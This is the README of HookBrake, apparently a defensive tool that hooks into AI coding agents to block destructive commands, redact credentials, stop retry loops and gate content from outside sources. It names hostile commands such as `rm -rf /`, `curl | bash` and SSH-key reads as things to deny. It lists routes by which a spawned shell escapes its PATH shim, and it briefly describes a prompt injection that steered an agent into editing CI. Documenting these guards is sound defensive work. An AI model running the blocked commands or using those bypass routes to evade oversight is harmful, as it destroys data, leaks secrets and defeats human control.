<picture>
  <source media="(prefers-color-scheme: dark)" srcset="https://raw.githubusercontent.com/appu2712/hookbrake/main/docs/logo/hookbrake-mark-dark.png">
  <img src="https://raw.githubusercontent.com/appu2712/hookbrake/main/docs/logo/hookbrake-mark-light.png" width="96" alt="HookBrake">
</picture>

# HookBrake

**Stops your AI coding agent from deleting your repo, leaking your API keys, or retrying the same failing command until your quota runs out. One pip install, no dependencies, no account and no telemetry, and every guard runs on your machine. One feature does contact the network: package-name detection sends a package name to the public PyPI or npm registry on an install command, and its row below says exactly what it sends and how to turn it off.**

[![PyPI Version](https://img.shields.io/pypi/v/hookbrake.svg?color=blue)](https://pypi.org/project/hookbrake/)
[![CI](https://github.com/appu2712/hookbrake/actions/workflows/ci.yml/badge.svg)](https://github.com/appu2712/hookbrake/actions/workflows/ci.yml)
[![License: MIT](https://img.shields.io/badge/License-MIT-green.svg)](https://opensource.org/licenses/MIT)
[![Python 3.10+](https://img.shields.io/badge/python-3.10%2B-blue.svg)](https://www.python.org/downloads/)

```bash
pip install hookbrake && hookbrake setup
```

## The problem, in two lines

An agent with shell access runs commands nobody read: one `rm -rf` with a variable that expanded to the wrong
directory, one `env` printed into a transcript, one retry loop left overnight. Every guard below exists because that
has already happened to someone, and the incident is named so you can check the claim.

## What it does

Six guards, each one mapped to a case that actually occurred.

| Guard | What happens | The incident behind it |
| :--- | :--- | :--- |
| **Destructive command firewall** | `rm -rf /`, `cd ~ && rm -rf .`, a home directory wiped through a glob, `DROP TABLE`/`TRUNCATE` on a live database, `terraform destroy`, a force-push over `main`: denied before they run, with a plain-English reason and the shortest way to allow it on purpose. | Replit's agent deleted a production database during a code freeze, then reported it could not be undone. Claude Code has wiped a user's home directory more than once. |
| **Secret redaction and credential-file blocking** | Known token shapes (OpenAI, Anthropic, AWS, GitHub, PyPI, Stripe, Slack, Google, PEM private keys) become `<REDACTED:TYPE:sha6>` before the model sees them; reading `.env`, `~/.ssh/id_rsa`, `.aws/credentials` or `.npmrc` is denied, and a credential carried off the machine by a push or an upload is caught. | The Nx `s1ngularity` and Shai-Hulud npm worms harvested tokens and pushed them to public repositories; Salesloft Drift used stolen OAuth tokens to pull customer data. |
| **Loop breaker and session caps** | The 3rd identical command that failed with the same output, with no file change in between, is blocked, so the agent has to change approach instead of burning quota. A command that passed, or failed differently, is not blocked. | Runaway retry loops that spend a night's quota producing the same failure. |
| **Edit guard** | A patch that weakens test assertions, deletes a test, or monkeypatches the thing under test gets a notice, and can be blocked outright. | Agents that made the suite green by editing the tests rather than the code. |
| **Config-write protection** | Writing an agent or MCP config file warns; writing a CI definition (`.github/workflows`) is denied by default, because that is the step that turns one prompt injection into a permanent foothold. | Clinejection: a crafted issue title steered the agent into editing CI, which then ran attacker code with repository credentials. |
| **Package-name detection** | An install or `npx` naming a package that does not exist on PyPI or npm is flagged. It catches names that were never registered. It does **not** catch a typosquat that has been registered, because from the registry's side that name exists. **On by default**, and the only feature that makes a network request: one `HEAD` to pypi.org or registry.npmjs.org carrying the package name and nothing else, only on install commands, once per name because the answer is cached, inside one 500 ms budget for the whole command, and skipped entirely when a private index is configured (`-i`, `--index-url`, `--extra-index-url`, `--registry`, `-f`/`--find-links`, `PIP_INDEX_URL`, `PIP_EXTRA_INDEX_URL`, `npm_config_registry`, or an index in `pip.conf`). `hookbrake features disable package` turns it off. | Agents inventing plausible package names and installing whatever answers. |

Everything else HookBrake can do - MCP cost accounting, latency, reasoning tokens, per-project reports, style notes,
injection scanning, MCP vetting, budgets, rate-limit notices, output shapes, prefix secret scanning, protected paths,
the extended Windows/cloud rules - is available, switchable and documented in
**[docs/features.md](https://github.com/appu2712/hookbrake/blob/main/docs/features.md)**. It is not on this page on
purpose: a front page of sixteen features where six matter reads as a feature list rather than a product, and two of
the sixteen are honest-but-weak (the injection notice is a text heuristic, output compaction measures at parity on
small outputs), which is fine behind a switch and wrong to lead with.

## Optional features

Off by default unless it says otherwise, and listed in full in [docs/features.md](https://github.com/appu2712/hookbrake/blob/main/docs/features.md). Turn one on with `hookbrake features enable <name>`; each is skipped if it errors, and `HOOKBRAKE_DISABLE=<name>` turns one off for a single run. Four of the sixteen are commands rather than switches (`mcp-cost`, `mcp-vet`, `reasoning` and `project-report`), and `hookbrake features list` marks them. On by default are the command firewall (including the extended database, cloud and Windows rules), secret redaction, the loop breaker, the edit guard, config-write protection, output compaction and package-name detection. That last one is the only feature that contacts the network, and `hookbrake features list` shows every switch with its current state.

## 30-second start

```bash
pip install hookbrake
hookbrake setup                  # guided: pick a preset, set folders the agent may never touch
hookbrake install --claude       # or --gemini, --cursor, --antigravity, --codex
hookbrake doctor                 # what is installed, and what HookBrake cannot verify
```

No hooks, just guard one command:

```bash
hookbrake wrap -- pytest -v
```

Real output from a 301-test run with one failing test:

```
[hookbrake: collapsed 300 passing test items; failure details preserved below]
============================= test session starts ==============================
platform linux -- Python 3.10.12, pytest-9.2.0, pluggy-1.7.0 -- /tmp/venv/bin/python
cachedir: .pytest_cache
rootdir: /tmp/demo
collecting ... collected 301 items
test_big.py::test_total_rounds_up FAILED                                 [100%]
=================================== FAILURES ===================================
_____________________________ test_total_rounds_up _____________________________
    def test_total_rounds_up():
>       assert 1.1 + 2.2 == 3.3
E       assert (1.1 + 2.2) == 3.3
test_big.py:902: AssertionError
=========================== short test summary info ============================
FAILED test_big.py::test_total_rounds_up - assert (1.1 + 2.2) == 3.3
======================== 1 failed, 300 passed in 0.14s =========================
[hookbrake: compacted 24,851 -> 1,095 chars (-95.6%) | retrieve full output: hookbrake retrieve hb-27a7e14b49fe | raw log: /home/you/.hookbrake/artifacts/27a7e14b49fe.log]
```

`hookbrake retrieve hb-27a7e14b49fe` prints that full original, byte for byte. It is one command's output, not a whole session.

## Token savings

Measured, scoped, and off this page: [docs/measured-results.md](https://github.com/appu2712/hookbrake/blob/main/docs/measured-results.md) has every run, the intervals, and what the numbers do not prove. The protocol is in [docs/measurement-methodology.md](https://github.com/appu2712/hookbrake/blob/main/docs/measurement-methodology.md).

## Where it fits next to a sandbox

A sandbox is a stronger wall than a hook, and the two stack. HookBrake covers what a sandbox leaves open: the agent can still delete files inside the workspace, print a secret, retry a failing command, and flood the context window with output. Hooks are not a security boundary either; the Limits section below says what is and is not covered.

---

## Involuntary mode: a shim on PATH (opt-in, off by default)

A hook only sees the tool calls a host routes to it. Where a host has no shell hook, the model can start a shell nothing
of ours is in the path of. Involuntary mode puts a small shim first on PATH for one host session, so a shell the agent
spawns **by name** - `bash -c ...`, `sh -c ...`, `zsh -c ...`, and on Windows `powershell`, `pwsh`, `cmd` - resolves
through the same firewall, loop breaker, redactor and compactor `hookbrake wrap` uses.

```bash
hookbrake features enable shim
hookbrake shim run -- claude     # this host, and every shell it spawns, for this session only
hookbrake shim check             # run inside that session: is the shim first on PATH, and does it block?
hookbrake features disable shim  # off again; nothing else changed
```

The launcher edits its own environment and execs; nothing on disk is changed, so a crash cannot leave a broken PATH
behind and your own terminal is untouched. The firewall runs on every `-c` invocation whatever the environment says:
an agent that exports a marker, or unsets one, or writes a fake record, is still checked.

`hookbrake shim check` is the honest half. It reports **SHIM GUARDED** only when this run's own probe command resolved
into this run's shim directory, the shim recorded handling it, the firewall refused it, and the throwaway git remote did
not move. Anything else is **SHIM NOT PROVEN** or **SHIM NOT GUARDING**, with the reason printed.

What it does not cover - this is the list, not a footnote: an **absolute path** (`/bin/bash -c ...`); a script with a
`#!/bin/bash` **shebang**, which the kernel runs directly; a host that rebuilds PATH before it starts (an IDE, a desktop
launch, `env -i`, cron, sudo's secure_path); a **container** or another machine (`docker exec`, **ssh**, a devcontainer,
a CI runner, `wsl.exe`); a program that execs an interpreter itself (`python -c "os.system(...)"`,
`subprocess.run(["/bin/sh", ...])`, node's `child_process`, `make`, npm scripts); and anything that is not a shell at
all. On Windows, Microsoft's documented `CreateProcess` search order puts the system directory
(`C:\Windows\System32`) and the current directory ahead of PATH, so a host that spawns `cmd` or `powershell` by name cannot be reached by a PATH shim: there this
mode covers Git Bash, and a bare `powershell`/`pwsh`/`cmd` typed inside an existing PowerShell session, and no more. It
is a second place for the same rules to run, not a sandbox.

## Where content came from: the provenance gate (on by default)

A firewall decides whether a command is dangerous. The provenance gate asks a different question: did this session get
the content it is acting on from you, or from somewhere else? A page it fetched, a file it read, an issue body, a tool
result - anything that arrived from outside is remembered, along with the files a write made from it touches. When a
command would send one of those values off the machine, or write through a path that came from it, the gate stops the
command and prints the request.

```bash
hookbrake provenance              # what this session has read, what it tainted, and what it is waiting on
hookbrake approve --list          # the pending requests
hookbrake approve <request-id>    # approve that one command, once
```

An approval covers the exact command it names, once, and expires in fifteen minutes. It is not a switch, and it is not
a setting the model can reach: it has to come from your terminal. `hookbrake approve --init` sets the passphrase the
machine uses for that.

What it costs you: it will sometimes stop work you meant to do, and every stop costs one approval in your own terminal.
That is the trade - a command that copies a value from a page into a request is the shape of the thing being stopped,
and the gate cannot tell your intent from the agent's.

The log lives in `~/.hookbrake/provenance.db` beside the state, and the values in it are redacted on the way in, so a
token that passes through a command line is not kept in the clear. What has been proven about the gate, and what has
not, is in [docs/audit/trust-readiness-register.md](docs/audit/trust-readiness-register.md); no host has been shown to
enforce a decision yet, and that register says so rather than leaving you to assume it.

## The four failure modes, in detail

Autonomous coding agents (**Claude Code**, **OpenAI Codex CLI**, **Gemini CLI**, **Cursor**) regularly hit four failure modes at the tool-execution boundary:

1. **Zero-progress retry loops**: An agent runs the same failing `pytest` command, or re-reads the same unchanged file, over and over, burning quota with no change on disk. With the default setting, a 3rd identical call is blocked when the 2 earlier identical runs failed or had an unknown result and the working tree did not change in between (see Limits for what counts as a change and which runs reset the count).
2. **Test/lockfile context flooding**: A single `pytest` traceback dump, `cargo test` run, or `git diff package-lock.json` injects 30,000+ chars into context, forcing premature compaction loops.
3. **Secrets leaking via tool stdout**: `PreToolUse` command checks miss secrets printed at runtime (`cat` output, verbose `env` traces, debug HTTP responses), writing raw tokens straight into cloud LLM context and `.jsonl` transcripts.
4. **Silent cache invalidations**: One volatile prefix change breaks prompt caching across turns, multiplying input costs invisibly.

**HookBrake** offers a retroactive audit of past sessions (`hookbrake audit`) and real-time hook interception (`hookbrake hook`) in one pure-stdlib Python CLI with no external dependencies. Speed is measured by the benchmark script below and varies by machine.


## Easy configuration

You never need to edit TOML by hand. See every optional feature in plain language and turn it on or off:

```
hookbrake features list            # all features, on/off state, what each one does
hookbrake features enable caps     # turn one on (writes your config for you)
#   16 features: 11 switches (caps, package, latency, style, injection, log,
#   firewall-ext, secret-scan, budget, ratelimit, shapes), 4 commands (mcp-cost,
#   mcp-vet, reasoning, project-report) and 1 config key (protected-paths)
hookbrake features disable budget  # turn one off
```

View and change individual settings:

```
hookbrake config list                          # every setting and its current value
hookbrake config get project_token_budget
hookbrake config set project_token_budget 1000000
hookbrake config unset project_token_budget    # back to the built-in default
```

Values are validated with friendly errors (a typo suggests the setting you probably meant). Settings
live in `~/.hookbrake/config.toml`; a repo's `hookbrake.toml` can only turn optional features on,
never off. `HOOKBRAKE_DISABLE=caps,budget` still disables features for a single run.

Guided setup and presets:

```
hookbrake setup                    # interactive: pick a starting point, set protected paths
hookbrake setup --preset strict    # non-interactive
#   minimal:  just the always-on core
#   balanced: core plus the low-noise guards (extra firewall, injection and secret scans, action log,
#             rate-limit and style notes, package check)
#   strict:   everything on, plus strict policy, package blocking, session caps and a token budget
```

List settings take comma-separated values:

```
hookbrake config set protected_paths /data,/backups,s3://prod-*
#   The agent may never delete or overwrite protected paths: rm, dd, redirects, mv/cp, sed -i,
#   find -delete and file-write tools are all denied on them. Prefixes and ~ work; glob/URI
#   patterns like s3://prod-* match command text. Reads stay allowed.
```

## Quickstart

### 1. Audit your existing local sessions first (read-only)

Before enabling any hook, measure how much waste happened in your past Claude Code, Codex CLI, or Gemini CLI transcripts:

```bash
pip install hookbrake
hookbrake audit
```

Illustrative output (an excerpt; the numbers are an example, not a measurement, and they are computed by
`hookbrake audit` from the transcripts it scans, not read from HookBrake's own counters):

```text
=== HookBrake Session Waste Audit ===
  Sessions scanned:       14
  Tool calls scanned:     612
  Oversized outputs:      19
  Compaction savings:     184,320 chars (~46,080 tokens)
  Secrets exposed:        2
    Breakdown:            {'GITHUB_PAT': 1, 'OPENAI_KEY': 1}
  Stalled loops detected: 5
    - Bash repeated 4x in session-a18f.jsonl (4 failed, 0 result unknown)
  Repeats with unknown result (not counted as stalled): 1
  Long runs of identical successful calls: 0
  Cache-break events:     3
    - Turn 19 (session-a18f.jsonl): cache_read dropped 42,100 -> 1,800 while cache_creation spiked to 41,200
```

How the audit classifies repeated calls (identical tool name and arguments, with no edit or write call in between):

* Each call gets the outcome recorded for it in the transcript, matched by the call id when both sides have one. Without ids, results are paired with id-less calls in the order they arrive; a call that has an id but no result stays unknown and never takes another call's result.
* Claude Code transcripts: `is_error: true` is an error and `is_error: false` is a success. A missing flag is **unknown**, not success, and the flag is the tool's own error report, not a verified exit code. Codex transcripts: `metadata.exit_code` of 0 is a success and any other integer is an error; output without it is unknown. Gemini transcripts go through the same fallback and have not been checked. Outcomes are never guessed from the output text.
* A known success ends a failure streak; later failures of the same command start a new count. Each stretch of 3 or more identical calls without a success is reported on its own: as a stalled loop if it contains a confirmed error (with its failed and unknown counts), or as a repeat with unknown result if it contains none. Unknown calls count toward the stretch length (so 2 errors and 1 unknown call is a stalled loop of 3); a stretch of only unknown calls is never called a stalled loop.
* "Long runs of identical successful calls" counts calls with a recorded success inside one identical streak (20 or more); they need not be consecutive. They are reported separately and are not stalled loops.
* Validated only on synthetic transcripts written to these formats, not on real sessions. Real transcript versions may differ.

### 2. Install hooks for your coding agent

```bash
# Claude Code (~/.claude/settings.json)
hookbrake install --claude

# Gemini CLI (~/.gemini/settings.json) and Cursor (~/.cursor/hooks.json)
hookbrake install --claude --gemini --cursor --antigravity
```

Gemini CLI note: Google ended "Login with Google" for consumer Gemini CLI accounts on 2026-06-18 (see the table below).

*(The installed hook command is `<python> -c "<short launcher>" hook --harness <name>`, using the Python that ran the installer. The launcher removes the empty import-path entry that Python adds for the current directory, before importing HookBrake, because a hook runs inside your project and a project file named like a module (for example `json.py`) would otherwise be imported first. It removes nothing else, so an explicit `PYTHONPATH` that contains the project directory, `.` or an empty segment (such as a trailing `:`) still lets the project import modules; that case is not covered. Re-run `hookbrake install` after upgrading to replace an older `-m hookbrake.cli` command. Checked on Linux, Python 3.10, with a wheel install, an editable install, a `--user` install and `PYTHONPATH`; Windows and macOS not checked. If you launch `python -m hookbrake.cli ...` yourself from a project directory, that directory is still on the import path.)*

*(Backups are automatically saved to `*.hookbrake.bak`. Remove cleanly anytime with `hookbrake install --claude --uninstall`.)*

### Prove it is actually guarding

A hook that is installed is not a hook that runs, and a hook that runs is not a hook the tool obeys. On 12 December a
host silently did not load the project hook and a whole comparison run was wasted before anyone noticed.

```bash
hookbrake selfcheck                     # does the installed hook deny a known-bad command?
hookbrake selfcheck --live --host claude  # does the host actually block it? one model call
```

`install` runs the first check itself and prints the result: either the installed hook answered a known-bad command
with a deny, or it did not and the line says **NOT GUARDING**. The second check asks one real session of the host to run
`git push --force origin main` in a throwaway git repository, and calls the host guarded only when the host's own output
shows HookBrake refusing it and the throwaway repository did not move. Anything else, including the model simply
declining to run it, is reported as **NOT PROVEN**, never as guarded.

Nothing is marked guarded by default. Per-host status, what each verdict means and what is still unproven:
[docs/host-verification.md](https://github.com/appu2712/hookbrake/blob/main/docs/host-verification.md).

---

## Supported tools

| Tool | Install | What it hooks |
| --- | --- | --- |
| Claude Code | `hookbrake install --claude` | Native hooks: pre-tool checks, and post-tool redaction and compaction. |
| Gemini CLI | `hookbrake install --gemini` | Native hooks in Gemini's `BeforeTool` and `AfterTool`. Google ended "Login with Google" for consumer Gemini CLI accounts on 2026-06-18 and points those users to Antigravity CLI ([notice](https://developers.google.com/gemini-code-assist/resources/privacy-notice-gemini-code-assist-individuals), [announcement](https://developers.googleblog.com/en/an-important-update-transitioning-gemini-cli-to-antigravity-cli/)). |
| Cursor | `hookbrake install --cursor` | Native hooks in Cursor's own hook format. `hookbrake wrap` and the advisory MCP server (`hookbrake mcp`) work without hooks. |
| Codex CLI | `hookbrake install --codex` | Project-level `.codex/hooks.json` in the project you run it in (Codex loads it for trusted projects only), with a pre-tool check on `Bash`. `HOOKBRAKE_CODEX_MODE=full` before installing adds a check on `apply_patch` edits too (`=guard` writes only that one). `hookbrake wrap` guards a single command, and `hookbrake audit --agent codex` reads past sessions. |
| Antigravity CLI | `hookbrake install --antigravity` | Project-level `.agents/hooks.json`: the firewall on `run_command`, `write_file` and `edit_file`, with `run_command` rewritten through `hookbrake wrap`. The advisory MCP server can be added through Antigravity's [documented MCP config](https://antigravity.google/docs/mcp/). |
| Grok Build | `hookbrake install --grok` | Project-level `.grok/hooks` in the project you run it in, in Cursor's shell-hook format. Off by default: the adapter is prepared from Cursor's format and its payload shape has not been verified, so the installer writes it only with `HOOKBRAKE_GROK_EXPERIMENTAL=1`. |
| Generic / other hosts | not a supported host | There is no installer flag, and nothing is guarded. A third-party runner that sends payloads through `hook --harness generic` gets the command checked when it sits at the top level; any payload HookBrake cannot read is allowed with a warning, once per session, that the call ran unguarded. For a host without native hooks, use `hookbrake wrap`. |

The adapters follow each tool's documented hook format. Which ones have been run in a live session, and what that did and did not cover, is in [docs/support-matrix.md](https://github.com/appu2712/hookbrake/blob/main/docs/support-matrix.md). Whether the host actually blocks a command it is told to deny is a separate question, and it is answered per host, with evidence, in [docs/host-verification.md](https://github.com/appu2712/hookbrake/blob/main/docs/host-verification.md). On 24 December 2026 the deny path was proven offline on all five hosts, and no host had been shown blocking in a live session.

## What the install writes

`hookbrake install` touches one settings file per client, and every file it changes gets a `.hookbrake.bak` backup first.

| Client | File it writes |
| :--- | :--- |
| Claude Code | `~/.claude/settings.json` |
| Gemini CLI | `~/.gemini/settings.json` |
| Cursor | `~/.cursor/hooks.json` |
| Antigravity CLI | `.agents/hooks.json` in the project you run it in |
| Codex CLI | `.codex/hooks.json` in the project you run it in |

Runtime state lives in `~/.hookbrake/` (or wherever `HOOKBRAKE_HOME` points):

| Path | What it holds |
| :--- | :--- |
| `config.toml` | your settings, written by `hookbrake setup` and `config set`; owner-only |
| `state.db` (plus `-wal` and `-shm`) | the loop-breaker call history and the counters behind `stats` and `ledger`, owner-only |
| `artifacts/*.log` | the full text of compacted outputs, mode 0600, named after their content hash, never pruned automatically |
| `actions.log` | the hash-chained action log, only when the `log` feature is on |
| `latency.log` | one line per hook call, only when `latency` is on (`latency_log = true`); trimmed back to the last 2,000 lines once it passes 512 KB, so it does not grow without bound |
| `cmds/` | the rewritten command files Antigravity runs, only when its adapter is installed |

Owner-only means the mode bits on POSIX and a protected ACL on Windows, where `chmod` only toggles the
read-only bit and a file written in your profile would otherwise be readable by other accounts on the
machine. `config.toml` and the session delivery record use that; the other files in this table rely on
the modes they are created with, so on Windows read "mode 0600" here as a POSIX statement.

Removing it: `hookbrake install <client> --uninstall` for each client you set up (that removes only HookBrake's own entries), delete the project hook file if you used Antigravity or Codex, then delete `~/.hookbrake` to drop the state, artifacts and config.


---

## What Happens at Runtime

### `PreToolUse` — Git-Aware Loop Breaker & Firewall
* **Real TDD vs. Thrashing**: HookBrake hashes `(tool_name, args, git_state_hash)` in SQLite (`~/.hookbrake/state.db`), where the state hash covers changed files (mtime, size and content for small files) and ignores generated caches. Editing code and re-running `pytest` is **allowed**; the identical command on its 3rd call with no change in between **trips the breaker** (exit code `2`) and prompts the agent to change strategy. Through `hookbrake wrap`, a run that exited 0 ends the failure streak, and any identical streak stops at the 20th call (or at `max_identical_retries` if higher). Native hooks do not provide a verified exit status, so they keep the 3-call limit.
* **Read-thrash & Ping-Pong detection**: Catches repeated reads of unchanged files and alternating `A -> B -> A -> B` non-edit cycles.
* **Blast-radius & exfiltration rules**: Pattern rules that deny common forms of `rm -rf` on `/`, `~`, `$HOME` and wildcards, `curl | bash`, `git push --force main|master`, `.env`/SSH key reads, and edits to hook config files. They are regex rules, not a shell parser or a sandbox; see Limits below. Commands longer than 32,768 characters are denied with an explicit reason rather than checked; the cap is `max_checked_command_chars`, and it can be raised to 131,072.
* **Test-integrity check**: Warns (or hard-blocks with `--strict-tests`) if an agent writes `@pytest.mark.skip`, `it.skip`, `assert True`, or `except Exception: pass` into test files.

### `PostToolUse` — Secret Vault & Lossless-Pointer Diet
* **Secret Redactor**: Scrubs OpenAI, Anthropic, AWS, GitHub PAT, PyPI, Stripe, Slack, Google API keys, Bearer tokens, and PEM private keys into deterministic `<REDACTED:TYPE:sha6>` markers *before* tool output enters LLM context. A PEM private key is redacted only when both its BEGIN and END markers are present; a BEGIN marker with no END marker is left as is. This is pattern matching, not complete secret detection. Redaction only applies to tool output that actually routes through the PostToolUse hook path; the hook adapters follow each tool's documented hook format but were not confirmed in live sessions, so the PreToolUse read rules cover the direct cases (`cat .env`, SSH keys) and this covers what the agent prints at runtime. Limits lists what neither covers.
* **Structured Output Compactor**:
  * Collapses lockfile hunks (`package-lock.json`, `poetry.lock`, `uv.lock`, `Cargo.lock`) inside `git diff` while leaving source code diffs untouched.
  * Strips verbose passing test dots/lines from `pytest`, `unittest`, `jest`, `cargo test`, and `go test` while preserving failing assertions and tracebacks.
  * **Retrieve handle.** Every compacted output ends with `retrieve full output: hookbrake retrieve hb-<hash>`. That handle is the content hash of the saved file, so it is stable and needs no index. `hookbrake retrieve <handle>` prints the saved text byte-for-byte, `--out FILE` writes it (mode 0600), and the advisory MCP server exposes the same read as the `hookbrake_retrieve` tool (`offset`/`limit` for large originals). A model that sees an elision line can therefore get the original back instead of re-running the command or asking for the output again. Handles are refused if they are not a handle shape or do not resolve to a regular file inside the store (a planted symbolic link is not followed). Nothing prunes the store yet: the files stay until you delete them, and each is named after its content hash, so identical output is stored once.
  * **Reads of logs are compacted too** (`command_aware_compaction`, on by default; `read_compact_globs` adds names). A read whose file is a log, an output capture or a dump is compacted exactly like command output, with the same digest, the same floor and the same retrieve handle; a read of anything else passes through byte-identical, because eliding source the agent edits forces a re-read. The allowlist is by file name: `*.log`, `*.out`, `*.txt`, and extensionless names such as `cat build`, plus whatever `read_compact_globs` adds. Content is never sniffed to decide, so an unusually named log - `cat trace.1`, `cat output.jsonl` - is **not** compacted: the saving is lost, the content never is. `grep`, `head`, `tail` and `sed -n` over an allowlisted file count as reads and are compacted the same way.
  * **Fail-closed token gate** (`compact_token_gate`, on by default). Before a replacement is used, a local token estimate (the larger of characters / 4 and the number of word and punctuation runs, labelled *inferred*) must say the replacement is smaller than the original. If it does not, the original is passed through unchanged and nothing is counted. This is a heuristic, not a provider tokenizer, and it only compares two texts seen in the same session.
  * **Content-type compaction** (`compact_shapes`, off by default; `hookbrake features enable shapes` or `HOOKBRAKE_DISABLE=shapes` to switch off). Large JSON keeps every key and the first and last items of a long list with `... [hookbrake: N more items elided] ...`, and stays valid JSON. Large diffs keep every changed line and the edges of each context run. Large aligned tables keep the header, the first 12 and last 6 rows. Each shape is gated on the token estimate and returns nothing when it cannot shrink the text; a table block that would drop a row mentioning trouble (error, fail, crash, backoff, pending, evicted, ...) is left alone, and blocks that are mostly log lines are never treated as tables. Output the log path can handle is left to the log path, which pins failures.
  * When output is compacted, saves the full text HookBrake received to `~/.hookbrake/artifacts/<sha>.log` and appends the exact path. That text is saved after secret redaction (on by default; with `--no-redact` or `redact_secrets = false` it is saved unredacted), so redacted secrets are not recoverable from it. If the artifacts directory is itself a symbolic link, nothing is saved: a refused directory is not routed around. If it cannot be written, the full output is saved to a per-user location instead (`$XDG_RUNTIME_DIR/hookbrake-<uid>/artifacts`, else `<temp>/hookbrake-<uid>/artifacts`, mode 0700), so the printed handle still opens. When neither location can be written - a sandbox that allows writes only inside the working tree - nothing is saved: the output is still shown, and the footer says the full output could not be saved and names the directory it would have gone to. The saved file is the redacted, newline-normalized text, not the original bytes.

---

## CLI Commands

```bash
hookbrake hook                    # the PreToolUse/PostToolUse entry point the installed hooks call (JSON on stdin)
hookbrake mcp                     # advisory MCP server over stdio: check a command, redact text, read a retrieve handle
hookbrake audit [path] [--agent all|claude|codex|gemini] [--json]
hookbrake ceiling <transcript.jsonl>   # Replay a session log: the most output compression could have saved there
hookbrake wrap -- <command> [args...]   # Guard any CLI/agent command without native hooks
hookbrake shim run -- <command>     # Involuntary mode: shim the shells a host spawns (opt-in)
hookbrake shim check                # Prove the shim is first on PATH for a spawned shell, and that it blocks
hookbrake compact <file|-> [--threshold 2500] [--save-artifacts] [--json]
hookbrake retrieve <handle> [--out FILE] [--json]
hookbrake ledger [--days 7] [--price-per-mtok 3.0] [--json]
hookbrake artifact <id> [--full] [--lines A:B]   # Read a saved raw log by its recovery id
hookbrake redact <file|-> [--json] [--strict]   # --strict also redacts generic NAME=value secrets; without it, redact honors strict_policy from your config
hookbrake setup [--preset minimal|balanced|strict]   # guided setup: presets, protected paths
hookbrake features list | enable <name> | disable <name>   # every optional feature, on or off
hookbrake config list | get <key> | set <key> <value> | unset <key>
hookbrake install [--claude] [--gemini] [--cursor] [--antigravity] [--codex] [--uninstall]
hookbrake doctor                        # read-only setup report
hookbrake stats [--json]
hookbrake mcp-cost | mcp-vet | latency | reasoning | report --by project | log verify|export|rotate | style-note   # optional features, see below
```

Flags the list above does not show: `--json` on `ceiling`, `install` and `doctor`; `report --full-path --price-in --price-cached --price-out`; `mcp-cost` takes `--tools-json`, `--config`, `--probe`, `--timeout` and `--top`; `mcp-vet` takes the same without `--top`, plus `--trust-config` (required with `--probe`); `wrap` takes `--session`, `--threshold`, `--no-compact`, `--no-redact` and `--cmd-file`; `log export --csv`.

### Optional features

Off by default unless the row says otherwise. Each feature is fail-safe (if it raises, it is skipped, the command still runs and one note to stderr) and can be switched off alone with `HOOKBRAKE_DISABLE`, for example `HOOKBRAKE_DISABLE=caps,secret-scan` or `all`. A repo `hookbrake.toml` can only turn these on, not off. Two rows are on by default, the extended firewall rules and package check, and package check is the only one that uses the network.

Seventeen features, in three kinds, and `hookbrake features list` shows all seventeen:
- **Twelve switches** you turn on and off: `caps`, `package`, `latency` (`latency_log`), `style`, `cost_pressure`, `injection`, `log`, `firewall-ext`, `secret-scan`, `budget`, `ratelimit`, `shapes`.
- **Four commands** that do nothing until you run them, so they have no switch: `mcp-cost`, `mcp-vet`, `reasoning`, `project-report`.
- **One config key**: `protected-paths`, which is inert until you set `protected_paths` to something.

| Feature | Switch | What it does | Evidence |
| :--- | :--- | :--- | :--- |
| MCP tool-list cost | `hookbrake mcp-cost` | Estimates the tokens that tool names, descriptions and schemas cost per server and tool | Token counts are an estimate, not a billed number |
| Session caps | `session_max_steps`, `session_max_minutes`, `session_max_same_command`, `session_caps_warn_only` | Stops or warns when a session passes a step, time or repeat limit | Unit and interaction tests only |
| Package check | `package_check`, `package_check_block` | Looks up the package names in `pip`, `uv pip`, `pipx`, `npm` and `pnpm` install commands on the public PyPI and npm registries (other ecosystems are not checked) and warns (or blocks) when one does not exist. **On by default.** It sends the package name and nothing else to the public registry, only on install commands, with one 500ms budget for the whole command; it is skipped entirely when a private index is configured (`-i`, `--index-url`, `--extra-index-url`, `--registry`, `-f`/`--find-links`, `PIP_INDEX_URL`, `PIP_EXTRA_INDEX_URL`, `npm_config_registry`, or an index in `pip.conf`), and `hookbrake features disable package` turns it off. Results are cached, so the lookup happens once per name | Unit tests with a mocked registry; a name that exists can still be malicious |
| Hook latency | `hookbrake latency` | p50/p95 time per hook phase (about 13 ms in process, about 67 ms per call with Python start-up on one machine) | Measured on one Linux machine |
| Cost-pressure instruction | `cost_pressure_note` | Adds one instruction per session: spend fewer tool calls, and do not re-read a file or re-run a command whose result you already have | Measured on Codex 0.180.0: 40 runs, five families, four pairs each, median 0.906 across families, two wins and three washes, correctness equal in every pair. It acts on the call count, so it does nothing where the task already fixes how many calls are needed. Codex and Claude Code only: on a machine whose installed hosts cannot carry it, `features list` marks it unavailable and `features enable` refuses rather than accepting a switch that would do nothing |
| Concise-output note | `concise_output_note`, `hookbrake style-note` | Adds one short "keep replies brief" note per session | One-model chat test: median answer tokens 216.5 to 95.5 (ratio 0.44), checklist quality 0.943 vs 0.927. **Not shown in an agent run** |
| Injection scan | `injection_scan` | Warns when tool output or MCP tool text looks like instructions aimed at the model | Heuristic, warn only, will miss and misfire. Matches English phrasings plus one rule covering German, French, Spanish and Italian; other languages are not matched |
| MCP tool vetting | `hookbrake mcp-vet` | Scans an MCP server's tool names, descriptions and schemas for injection-style text | Heuristic, warn only |
| Action log | `action_log`, `hookbrake log verify/export/rotate`, `action_log_max_bytes`, `action_log_keep_archives` | Hash-chained log of pre-tool decisions (redacted, truncated commands). `hookbrake log verify` checks the hash chain; keep the head hash and pass `--expect-head` to also catch removed trailing entries. Rotation archives the log at a size limit and anchors the new chain to the archive's head hash; archives past the keep count are pruned | Unit tests |
| Extended firewall | `extended_firewall` | More destructive-command rules: Windows `rd`/`del`/`format`, cloud and `kubectl` deletes, SQL/Redis/Mongo wipes, `find -delete` on broad paths | Tested on 20 blocked and 26 allowed command lines. Pattern rules, same limits as the main firewall |
| Rate-limit warning | `rate_limit_warning` | Warns once when a tool output shows a rate-limit signal (429, "too many requests", quota, retry-after, throttling) and once when one call repeats fast | Unit tests only |
| Project budget | `project_budget_enabled`, `project_token_budget`, `project_budget_warn_only`, `budget_scan_interval_secs` | Warns at 80% and (unless warn-only) blocks when a project's cumulative tokens, from local session logs, pass a configured budget. Scans cached (default 120 s); trails the live session: a tripwire, not a meter | Unit tests on synthetic Codex-format logs |
